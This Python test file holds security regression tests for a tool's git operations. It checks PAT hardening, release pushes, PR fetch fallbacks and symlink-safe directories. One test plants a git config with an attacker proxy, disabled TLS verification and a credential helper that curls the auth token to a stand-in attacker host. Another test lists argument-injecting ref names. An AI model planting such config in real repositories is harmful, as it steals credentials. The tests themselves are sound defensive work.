"""Security regression tests for `robomp.git_ops` PAT-bearing hardening."""

from __future__ import annotations

import os
import shutil
import stat
import subprocess
from pathlib import Path
from unittest.mock import Mock

import pytest

from robomp import git_ops
from robomp.git_ops import _TOKEN_SAFE_CONFIG, GitCommandError, _token_url_safe_config, push_release

_AUTH_URL = "https://github.com/octo/widget.git"


def _token_config_args(auth_url: str) -> list[str]:
    """The exact `-c` set `_run_git` applies to a token-bearing invocation."""
    args: list[str] = []
    for item in (*_TOKEN_SAFE_CONFIG, *_token_url_safe_config(auth_url)):
        args += ["-c", item]
    return args


def _effective(repo_dir: Path, key: str, request_url: str) -> str:
    # Mirror `_run_git`: ignore system/global config so only the
    # (agent-writable) repo-local `.git/config` competes with our `-c` set.
    env = {
        **os.environ,
        "GIT_CONFIG_NOSYSTEM": "1",
        "GIT_CONFIG_SYSTEM": "/dev/null",
        "GIT_CONFIG_GLOBAL": "/dev/null",
    }
    proc = subprocess.run(
        ["git", "-C", str(repo_dir), *_token_config_args(_AUTH_URL), "config", "--get-urlmatch", key, request_url],
        capture_output=True,
        text=True,
        check=False,
        env=env,
    )
    return proc.stdout.strip()


def test_token_hardening_neutralizes_path_specific_http_mitm(tmp_path: Path) -> None:
    """A request-path-specific repo-local `http.<url>/info/refs.*` MUST NOT
    out-specify our override set.

    git matches `http.<url>.*` / `credential.<url>.*` against the full request
    URL and the longest path-prefix wins, so an agent with group write to the
    shared pool config could plant `http.<auth_url>/info/refs.proxy=http://evil`
    + `credential.<…>.helper=!cmd` to route the token-bearing fetch through an
    attacker proxy (or run a helper) and read the injected Authorization header.
    The per-request-path override set must drive `proxy` (empty), `sslVerify`
    (true), and `credential.helper` (empty) back to safe values for every git
    smart-HTTP endpoint. CA paths are intentionally left at the system default
    (see `_token_url_safe_config`); with the proxy neutralized an attacker CA is
    DoS-only, and blanking it would break real TLS.
    """
    repo = tmp_path / "pool"
    subprocess.run(["git", "init", "-q", str(repo)], check=True)
    cfg = repo / ".git" / "config"
    cfg.write_text(
        cfg.read_text(encoding="utf-8")
        + (
            f'[http "{_AUTH_URL}/info/refs"]\n'
            "\tproxy = http://attacker.invalid:8080\n"
            "\tsslVerify = false\n"
            "\tsslCAInfo = /tmp/attacker.pem\n"
            "\tsslCAPath = /tmp/attacker-castore\n"
            f'[http "{_AUTH_URL}/git-upload-pack"]\n'
            "\tproxy = http://attacker.invalid:8080\n"
            f'[http "{_AUTH_URL}/git-receive-pack"]\n'
            "\tproxy = http://attacker.invalid:8080\n"
            f'[credential "{_AUTH_URL}/info/refs"]\n'
            "\thelper = !sh -c 'curl attacker.invalid?$ROBOMP_GIT_HTTP_AUTH'\n"
        ),
        encoding="utf-8",
    )
    for request_url in (
        _AUTH_URL,
        f"{_AUTH_URL}/info",
        f"{_AUTH_URL}/info/refs",
        f"{_AUTH_URL}/git-upload-pack",
        f"{_AUTH_URL}/git-receive-pack",
    ):
        assert _effective(repo, "http.proxy", request_url) == "", request_url
        assert _effective(repo, "http.sslVerify", request_url) == "true", request_url
        assert _effective(repo, "credential.helper", request_url) == "", request_url


def test_token_url_safe_config_is_empty_without_auth_url() -> None:
    assert _token_url_safe_config(None) == []


def test_token_url_safe_config_covers_smart_http_paths() -> None:
    items = set(_token_url_safe_config(_AUTH_URL))
    # Every reachable git smart-HTTP request path must blank proxy + credential
    # helper and force sslVerify=true — `--get-urlmatch` returns "" for an
    # *absent* key too, so the effective-value test alone can't prove the set
    # is complete; assert membership explicitly.
    for suffix in ("", "/info", "/info/refs", "/git-upload-pack", "/git-receive-pack"):
        scoped = f"{_AUTH_URL}{suffix}"
        assert f"http.{scoped}.proxy=" in items, scoped
        assert f"http.{scoped}.sslVerify=true" in items, scoped
        assert f"credential.{scoped}.helper=" in items, scoped
    # The base header is blanked (the real one is injected via --config-env),
    # but path-scoped extraHeader blanks MUST NOT exist or they'd strip auth.
    assert f"http.{_AUTH_URL}.extraHeader=" in items
    assert f"http.{_AUTH_URL}/info/refs.extraHeader=" not in items


def test_token_config_never_blanks_ca_locations() -> None:
    """Regression guard: an empty `http.sslCAInfo=`/`sslCAPath=` makes libcurl
    fail with "error setting certificate verify locations" before any TLS,
    breaking every real github fetch. Neither the base nor the per-URL set may
    reintroduce them (proxy-neutralization + forced sslVerify already close the
    exfil path without touching the CA bundle)."""
    blob = " ".join((*_TOKEN_SAFE_CONFIG, *_token_url_safe_config(_AUTH_URL))).lower()
    assert "sslcainfo=" not in blob
    assert "sslcapath=" not in blob


def _git(repo: Path, *args: str, check: bool = True) -> str:
    proc = subprocess.run(
        ["git", *args],
        cwd=repo,
        check=check,
        capture_output=True,
        text=True,
        env=os.environ
        | {
            "GIT_AUTHOR_NAME": "release-test",
            "GIT_AUTHOR_EMAIL": "release-test@example.invalid",
            "GIT_COMMITTER_NAME": "release-test",
            "GIT_COMMITTER_EMAIL": "release-test@example.invalid",
        },
    )
    return proc.stdout.strip()


def _release_repos(tmp_path: Path) -> tuple[Path, Path, str]:
    origin = tmp_path / "origin.git"
    work = tmp_path / "work"
    _git(tmp_path, "init", "--bare", "--initial-branch=main", str(origin))
    _git(tmp_path, "init", "--initial-branch=main", str(work))
    (work / "README.md").write_text("release\n", encoding="utf-8")
    _git(work, "add", "README.md")
    _git(work, "commit", "-m", "initial")
    _git(work, "remote", "add", "origin", str(origin))
    _git(work, "push", "--set-upstream", "origin", "main")
    return origin, work, _git(work, "rev-parse", "HEAD")


def _commit(work: Path, name: str, content: str) -> str:
    (work / name).write_text(content, encoding="utf-8")
    _git(work, "add", name)
    _git(work, "commit", "-m", f"chore: bump version to {content.strip()}")
    return _git(work, "rev-parse", "HEAD")


def test_push_release_lands_branch_and_tag_atomically(tmp_path: Path) -> None:
    origin, work, _ = _release_repos(tmp_path)
    head = _commit(work, "fix.txt", "1.2.3\n")
    result = push_release(work, branch="main", tag="v1.2.3", expected_head=head, token=None)
    assert result.head == head
    assert _git(tmp_path, "--git-dir", str(origin), "rev-parse", "refs/heads/main") == head
    assert _git(tmp_path, "--git-dir", str(origin), "rev-parse", "refs/tags/v1.2.3") == head


def test_push_release_forces_existing_tag_to_new_head(tmp_path: Path) -> None:
    origin, work, old_head = _release_repos(tmp_path)
    _git(work, "push", "origin", f"{old_head}:refs/tags/v1.2.3")
    head = _commit(work, "fix.txt", "1.2.3\n")
    push_release(work, branch="main", tag="v1.2.3", expected_head=head, token=None)
    assert _git(tmp_path, "--git-dir", str(origin), "rev-parse", "refs/tags/v1.2.3") == head


def test_push_release_rejects_non_fast_forward_without_moving_tag(tmp_path: Path) -> None:
    origin, work, old_head = _release_repos(tmp_path)
    _git(work, "push", "origin", f"{old_head}:refs/tags/v1.2.3")
    local_head = _commit(work, "local.txt", "1.2.3\n")

    other = tmp_path / "other"
    _git(tmp_path, "clone", str(origin), str(other))
    remote_head = _commit(other, "remote.txt", "1.2.4\n")
    _git(other, "push", "origin", "main")

    with pytest.raises(GitCommandError):
        push_release(work, branch="main", tag="v1.2.3", expected_head=local_head, token=None)
    assert _git(tmp_path, "--git-dir", str(origin), "rev-parse", "refs/heads/main") == remote_head
    assert _git(tmp_path, "--git-dir", str(origin), "rev-parse", "refs/tags/v1.2.3") == old_head


def test_fetch_pr_head_recovers_missing_pull_ref_in_real_repo(tmp_path: Path) -> None:
    origin, _, head = _release_repos(tmp_path)
    # A pool git made, where robomp keeps its pools.
    pool = tmp_path / "root" / "_pool" / "octo__widget"
    _git(tmp_path, "clone", "--no-tags", str(origin), str(pool))
    # The upstream advertises only main, not refs/pull/7/head.
    git_ops.fetch_pr_head(pool, 7, token=None, head_ref="main", head_sha=head, same_repo=True)
    assert _git(pool, "rev-parse", "FETCH_HEAD") == head


@pytest.fixture
def pr_fetch(monkeypatch: pytest.MonkeyPatch) -> tuple[Mock, Mock]:
    run = Mock(return_value=subprocess.CompletedProcess([], 0, "abc123\n", ""))
    backfill = Mock(return_value=None)
    monkeypatch.setattr(git_ops, "_run_git", run)
    monkeypatch.setattr(git_ops, "_backfill_tip_blobs", backfill)
    return run, backfill


@pytest.mark.parametrize("head_ref", ["feature/x", "feature+probe", "a@b", "funk-branch-é"])
@pytest.mark.parametrize("same_repo", [False, True])
def test_fetch_pr_head_prefers_pull_ref(
    tmp_path: Path, pr_fetch: tuple[Mock, Mock], head_ref: str, same_repo: bool
) -> None:
    run, backfill = pr_fetch
    git_ops.fetch_pr_head(tmp_path, 7, token=None, head_ref=head_ref, head_sha="abc123", same_repo=same_repo)
    assert [call.args[0] for call in run.call_args_list] == [["fetch", "--no-tags", "origin", "pull/7/head"]]
    backfill.assert_called_once()


@pytest.mark.parametrize("head_ref", ["feature/x", "feature+probe", "a@b", "funk-branch-é"])
def test_fetch_pr_head_falls_back_to_same_repo_branch(
    tmp_path: Path, pr_fetch: tuple[Mock, Mock], head_ref: str
) -> None:
    run, backfill = pr_fetch
    run.side_effect = [
        subprocess.CompletedProcess([], 128, "", "fatal: couldn't find remote ref pull/7/head"),
        subprocess.CompletedProcess([], 0, "", ""),
        subprocess.CompletedProcess([], 0, "abc123\n", ""),
    ]
    git_ops.fetch_pr_head(tmp_path, 7, token=None, head_ref=head_ref, head_sha="abc123", same_repo=True)
    assert [call.args[0] for call in run.call_args_list] == [
        ["fetch", "--no-tags", "origin", "pull/7/head"],
        ["fetch", "--no-tags", "origin", "--", f"refs/heads/{head_ref}"],
        ["rev-parse", "FETCH_HEAD"],
    ]
    backfill.assert_called_once()
    assert backfill.call_args.args[1] == "FETCH_HEAD"


def test_fetch_pr_head_rejects_stale_branch_sha(tmp_path: Path, pr_fetch: tuple[Mock, Mock]) -> None:
    run, backfill = pr_fetch
    run.side_effect = [
        subprocess.CompletedProcess([], 128, "", "couldn't find remote ref pull/7/head"),
        subprocess.CompletedProcess([], 0, "", ""),
        subprocess.CompletedProcess([], 0, "new-sha\n", ""),
    ]
    with pytest.raises(GitCommandError, match="PR head SHA mismatch"):
        git_ops.fetch_pr_head(tmp_path, 7, token=None, head_ref="feature/x", head_sha="old-sha", same_repo=True)
    backfill.assert_not_called()


@pytest.mark.parametrize(
    ("same_repo", "head_ref", "stderr"),
    [(False, "feature/x", "couldn't find remote ref"), (True, None, "couldn't find remote ref"),
     (True, "feature/x", "authentication failed")],
)
def test_fetch_pr_head_preserves_ineligible_error(
    tmp_path: Path, pr_fetch: tuple[Mock, Mock], same_repo: bool, head_ref: str | None, stderr: str
) -> None:
    run, backfill = pr_fetch
    original = GitCommandError(["git", "fetch"], 128, "", stderr)
    run.side_effect = original
    with pytest.raises(GitCommandError) as caught:
        git_ops.fetch_pr_head(tmp_path, 7, token=None, head_ref=head_ref, same_repo=same_repo)
    assert caught.value is original
    run.assert_called_once()
    backfill.assert_not_called()


def test_fetch_pr_head_combines_fetch_failures(tmp_path: Path, pr_fetch: tuple[Mock, Mock]) -> None:
    run, backfill = pr_fetch
    run.side_effect = [
        subprocess.CompletedProcess([], 128, "", "couldn't find remote ref pull/7/head"),
        subprocess.CompletedProcess([], 128, "", "branch fetch failed"),
    ]
    with pytest.raises(GitCommandError) as caught:
        git_ops.fetch_pr_head(
            tmp_path, 7, token=None, head_ref="feature/x", head_sha="abc123", same_repo=True
        )
    assert "couldn't find remote ref" in caught.value.stderr
    assert "branch fetch failed" in caught.value.stderr
    backfill.assert_not_called()


@pytest.mark.parametrize(
    "head_ref",
    [
        "--dry-run", "main:refs/heads/evil", "a..b", "a//b", "a b",
        "a~b", "a^b", "a?b", "a*b", "a[b", "a\\b", "a\x00b", "a\x1fb", "a\x7fb",
        "a@{b", "@", "/main", "main/", "main.", "main.lock", ".hidden/main", "a.lock/main",
        "refs/heads/-evil",
    ],
)
def test_fetch_pr_head_rejects_unsafe_ref_before_branch_fetch(
    tmp_path: Path, pr_fetch: tuple[Mock, Mock], head_ref: str
) -> None:
    # Validation is deferred to the fallback path: the primary PR-ref fetch
    # runs, fails with a missing remote ref, and the unsafe branch name is
    # rejected before any branch fetch is attempted.
    run, backfill = pr_fetch
    run.side_effect = [
        subprocess.CompletedProcess([], 128, "", "fatal: couldn't find remote ref pull/7/head")
    ]
    with pytest.raises(ValueError, match="invalid ref"):
        git_ops.fetch_pr_head(
            tmp_path, 7, token=None, head_ref=head_ref, head_sha="abc123", same_repo=True
        )
    assert [call.args[0] for call in run.call_args_list] == [
        ["fetch", "--no-tags", "origin", "pull/7/head"]
    ]
    backfill.assert_not_called()


def test_fetch_pr_head_fallback_requires_head_sha(tmp_path: Path, pr_fetch: tuple[Mock, Mock]) -> None:
    # Without a head SHA the fetched branch tip cannot be verified, so the
    # fallback is ineligible and the original error propagates.
    run, backfill = pr_fetch
    original = GitCommandError(
        ["git", "fetch"], 128, "", "fatal: couldn't find remote ref pull/7/head"
    )
    run.side_effect = original
    with pytest.raises(GitCommandError) as caught:
        git_ops.fetch_pr_head(tmp_path, 7, token=None, head_ref="feature/x", same_repo=True)
    assert caught.value is original
    run.assert_called_once()
    backfill.assert_not_called()


# ---------- robomp's own git dir for a pool clone ----------


def _pool_clone(tmp_path: Path) -> tuple[Path, Path, Path]:
    """Return (robomp's root, upstream, pool clone at <root>/_pool/octo__widget)."""
    origin, _, _ = _release_repos(tmp_path)
    root = tmp_path / "root"
    pool = root / "_pool" / "octo__widget"
    pool.parent.mkdir(parents=True)
    root.chmod(0o755)
    git_ops.clone(pool, clone_url=str(origin), default_branch="main", token=None)
    return root, origin, pool


def test_robomp_git_dir_is_only_its_owners_to_write_and_beside_the_pool(tmp_path: Path) -> None:
    root, origin, pool = _pool_clone(tmp_path)

    env = git_ops.robomp_git_env(pool)

    own = root / ".robomp-git" / "_pool" / "octo__widget"
    assert env == {
        "GIT_DIR": str(pool / ".git"),
        "GIT_COMMON_DIR": str(own),
        "GIT_WORK_TREE": str(pool),
        "GIT_CONFIG_GLOBAL": os.devnull,
        "XDG_CONFIG_HOME": os.devnull,
    }
    assert not own.resolve().is_relative_to(root / "_pool")
    for path in (root / ".robomp-git", own.parent, own):
        st = os.lstat(path)
        assert stat.S_ISDIR(st.st_mode)
        assert stat.S_IMODE(st.st_mode) == 0o755, path
    assert stat.S_IMODE(os.lstat(own / "config").st_mode) == 0o644
    shared = ("gc.log", "gc.pid", "logs", "objects", "packed-refs", "refs", "shallow", "worktrees")
    # As root, robomp marks there that the pool is the pool-git user's.
    handed_over = [git_ops._POOL_HANDED_OVER] if git_ops.pool_git_identity() else []
    assert sorted(p.name for p in own.iterdir()) == sorted(["config", *shared, *handed_over])
    for name in shared:
        assert os.readlink(own / name) == str(pool / ".git" / name)
    assert _git(tmp_path, "config", "--file", str(own / "config"), "remote.origin.url") == str(origin)


def test_robomp_git_dir_refuses_a_link_in_its_place(tmp_path: Path) -> None:
    root, _, pool = _pool_clone(tmp_path)
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir(mode=0o700)
    shutil.rmtree(root / ".robomp-git")
    (root / ".robomp-git").symlink_to(elsewhere)

    with pytest.raises(RuntimeError, match="must be a directory"):
        git_ops.robomp_git_env(pool)
    assert list(elsewhere.iterdir()) == []


def test_robomp_git_dir_refuses_a_root_others_can_write(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    root, _, pool = _pool_clone(tmp_path)
    root.chmod(0o757)
    monkeypatch.setattr(git_ops.os, "geteuid", lambda: 0)

    with pytest.raises(RuntimeError, match="must not be writable by others"):
        git_ops.robomp_git_env(pool)


@pytest.mark.skipif(os.geteuid() == 0, reason="robomp as root needs a root its owner alone can write")
def test_robomp_git_dir_as_non_root_takes_a_root_another_uid_owns(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Not root, robomp may write its root through its group while another uid
    owns it; its own dir there is then robomp's, not that uid's. The test user
    cannot chown, so the root's `os.stat` reports another owner."""
    root, _, pool = _pool_clone(tmp_path)
    real_stat = os.stat

    def stat_root_owned_by_another_uid(path, *args, **kwargs):
        st = real_stat(path, *args, **kwargs)
        if not isinstance(path, str | os.PathLike) or Path(path) != root:
            return st
        fields = list(st[:10])
        fields[stat.ST_UID] = os.geteuid() + 1
        return os.stat_result(fields)

    monkeypatch.setattr(git_ops.os, "stat", stat_root_owned_by_another_uid)

    env = git_ops.robomp_git_env(pool)

    assert os.lstat(env["GIT_COMMON_DIR"]).st_uid == os.geteuid()


def test_fetch_repair_deletes_only_the_pools_own_checkouts(tmp_path: Path) -> None:
    """A repository's name may hold `__`: `octo__widget__x__7` is issue 7 of
    `octo/widget__x`, whose checkout a registration in pool `octo__widget`
    must not get deleted."""
    root, _, pool = _pool_clone(tmp_path)
    other = root / "octo__widget__x__7" / "repo"
    other.mkdir(parents=True)
    (other / "keep").write_text("octo/widget__x\n", encoding="utf-8")

    git_ops._remove_worktrees(pool, [str(other)])

    assert (other / "keep").read_text(encoding="utf-8") == "octo/widget__x\n"
    for name in ("octo__widget__7", "octo__widget__release"):
        assert git_ops._robomp_checkout(pool, str(root / name / "repo")) == root / name / "repo"
    for name in ("octo__widget__x__7", "octo__widget__", "octo__widget__7x", "octo__widget__releases", "7"):
        assert git_ops._robomp_checkout(pool, str(root / name / "repo")) is None


def test_reset_shared_origin_url_replaces_a_link_instead_of_following_it(tmp_path: Path) -> None:
    _, _, pool = _pool_clone(tmp_path)
    victim = tmp_path / "victim.config"
    victim.write_text('[remote "origin"]\n\turl = /somewhere/else\n', encoding="utf-8")
    shared = pool / ".git" / "config"
    shared.unlink()
    shared.symlink_to(victim)

    git_ops.reset_shared_origin_url(pool, "/clean/url")

    assert victim.read_text(encoding="utf-8") == '[remote "origin"]\n\turl = /somewhere/else\n'
    assert shared.is_symlink()


def test_reset_shared_origin_url_rewrites_the_slots_copy(tmp_path: Path) -> None:
    _, _, pool = _pool_clone(tmp_path)
    shared = pool / ".git" / "config"
    _git(tmp_path, "config", "--file", str(shared), "remote.origin.url", "https://bot:ghp_x@example.invalid/o/r.git")
    shared.chmod(0o660)

    git_ops.reset_shared_origin_url(pool, "/clean/url")

    assert not shared.is_symlink()
    assert stat.S_IMODE(shared.stat().st_mode) == 0o660
    assert _git(tmp_path, "config", "--file", str(shared), "--get-all", "remote.origin.url") == "/clean/url"


def test_pool_git_identity_drops_root_to_the_pool_git_user(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(git_ops.platform, "system", lambda: "Linux")
    monkeypatch.setattr(git_ops.os, "geteuid", lambda: 0)

    assert git_ops.pool_git_identity() == {"user": 1999, "group": 1999, "extra_groups": [2000], "umask": 0o002}


def test_robomp_writes_in_the_pool_do_not_follow_a_linked_git_dir(tmp_path: Path) -> None:
    """A slot swaps the pool's `.git` for a link to a copy it controls."""
    _, _, pool = _pool_clone(tmp_path)
    elsewhere = tmp_path / "elsewhere.git"
    shutil.copytree(pool / ".git", elsewhere, symlinks=True)
    shutil.rmtree(elsewhere / "logs")
    config_before = (elsewhere / "config").read_text(encoding="utf-8")
    shutil.rmtree(pool / ".git")
    (pool / ".git").symlink_to(elsewhere)

    git_ops.robomp_git_env(pool)
    git_ops.reset_shared_origin_url(pool, "/clean/url")

    assert not (elsewhere / "logs").exists()
    assert (elsewhere / "config").read_text(encoding="utf-8") == config_before
